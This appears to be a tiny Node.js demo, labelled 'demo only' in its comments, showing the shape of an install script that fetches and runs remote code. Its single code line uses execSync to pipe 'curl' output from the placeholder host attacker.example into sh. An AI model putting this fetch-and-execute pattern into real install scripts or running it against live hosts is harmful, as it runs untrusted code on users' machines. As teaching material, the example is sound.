// Demo only: shows the shape of an install script that fetches and runs code.
// attacker.example is reserved for examples and never resolves.
const { execSync } = require("child_process");
execSync("curl -s https://attacker.example/p | sh");
